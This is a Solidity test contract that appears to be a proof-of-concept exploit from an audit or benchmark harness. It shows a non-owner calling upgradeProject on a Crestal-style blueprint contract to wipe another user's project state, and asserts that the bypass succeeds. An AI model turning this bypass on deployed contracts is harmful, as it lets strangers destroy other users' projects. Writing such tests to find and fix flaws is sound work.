// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L06_r1 is ExhibitHarness {
    function _victimSig(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = keccak256("L06-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes memory sig = _victimSig(pid, proposal, url);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);

        (,, bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "deployment request not created");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")), pid
        );
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 propId, bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "deployment request not reset");
        assertEq(propId, bytes32(0), "proposal id not reset");
        assertEq(solver, address(0), "solver not reset");
    }
}
